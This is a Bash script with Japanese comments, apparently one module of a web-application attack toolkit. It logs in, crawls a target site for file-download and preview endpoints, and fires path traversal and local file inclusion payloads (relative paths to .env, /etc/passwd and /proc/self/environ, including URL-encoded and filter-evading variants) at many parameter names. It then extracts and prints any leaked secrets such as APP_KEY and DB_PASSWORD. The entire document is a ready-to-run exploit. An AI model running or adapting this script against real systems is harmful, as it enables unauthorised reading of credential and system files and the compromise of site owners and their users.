#!/bin/bash
# パストラバーサル / LFI
# クロールで発見した「ファイルパスをパラメータで受け取る」エンドポイントを対象に試行

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== パストラバーサル / LFI ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてファイル/パス系パラメータを持つエンドポイントを発見
log "Step1: サイトをクロールしてファイル系エンドポイントを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# ファイル操作系のURLを抽出
FILE_ENDPOINTS=()
log "Step2: ファイル/パス系URLを抽出..."
FILE_PATHS=$(find_urls_matching "(file|download|preview|attachment|path|doc|export|read|load)")
for path in $FILE_PATHS; do
    ok "ファイル系URL発見: $path"
    FILE_ENDPOINTS+=("$path")
done

# フォームのactionからも探す
FILE_FORMS=$(find_forms_matching "(file|download|preview|upload|export)")
for action in $FILE_FORMS; do
    ok "ファイル系フォーム発見: $action"
    FILE_ENDPOINTS+=("$action")
done
sleep_delay

# クロールで見つからない場合はよくあるパスを試す
if [ ${#FILE_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。よくあるファイル系パスを試行..."
    FALLBACK=(
        "/files/preview" "/download" "/file" "/attachment"
        "/files/download" "/export" "/read" "/view"
    )
    for path in "${FALLBACK[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${path}?path=test&file=test&name=test")
        if [ "$CODE" != "404" ] && [ "$CODE" != "000" ]; then
            ok "レスポンスあり: $path (HTTP $CODE)"
            FILE_ENDPOINTS+=("$path")
        fi
        sleep 0.2
    done
fi
sleep_delay

# Step3: 各エンドポイントにパストラバーサルを試行
PAYLOADS=(
    "../../.env"
    "../../../.env"
    "../../../../.env"
    "../../../etc/passwd"
    "../../../../etc/passwd"
    "../../../../../../etc/passwd"
    "../../../proc/self/environ"
    "..%2F..%2F.env"
    "..%2F..%2F..%2Fetc%2Fpasswd"
    "%2e%2e%2f%2e%2e%2f.env"
    "....//....//....//etc/passwd"
)

PARAM_NAMES=("path" "file" "name" "filename" "filepath" "doc" "page" "src" "url" "load")

for endpoint in $(printf '%s\n' "${FILE_ENDPOINTS[@]}" | sort -u | head -5); do
    log "対象: $endpoint"
    for param in "${PARAM_NAMES[@]}"; do
        # パラメータが有効かチェック
        BASELINE_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=test.txt")
        [ "$BASELINE_CODE" = "404" ] && [ "$param" != "path" ] && continue
        ok "パラメータ候補: ${endpoint}?${param}= (HTTP $BASELINE_CODE)"

        for payload in "${PAYLOADS[@]}"; do
            RESP=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
                "$BASE_URL${endpoint}?${param}=${payload}")
            CODE=$(curl -s -o /dev/null -w "%{http_code}" \
                -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
                "$BASE_URL${endpoint}?${param}=${payload}")

            if echo "$RESP" | grep -qE "APP_KEY|DB_PASSWORD|NEW_RELIC|SECRET"; then
                ok "!!! .env ファイル取得成功: ${endpoint}?${param}=${payload} !!!"
                echo "$RESP" | grep -E "^(APP_KEY|DB_|NEW_RELIC_LICENSE|SECRET)" | head -5
            elif echo "$RESP" | grep -qE "root:x:|www-data:|nobody:"; then
                ok "!!! /etc/passwd 取得成功: ${endpoint}?${param}=${payload} !!!"
                echo "$RESP" | head -5
            elif [ "$CODE" = "200" ] && [ "${#RESP}" -gt 50 ] && [ "$CODE" != "$BASELINE_CODE" ]; then
                warn "200 OK・既知パターンなし: ${endpoint}?${param}=${payload} (${#RESP} bytes)"
            fi
            sleep 0.3
        done
        break
    done
done

log "LFI 攻撃完了"
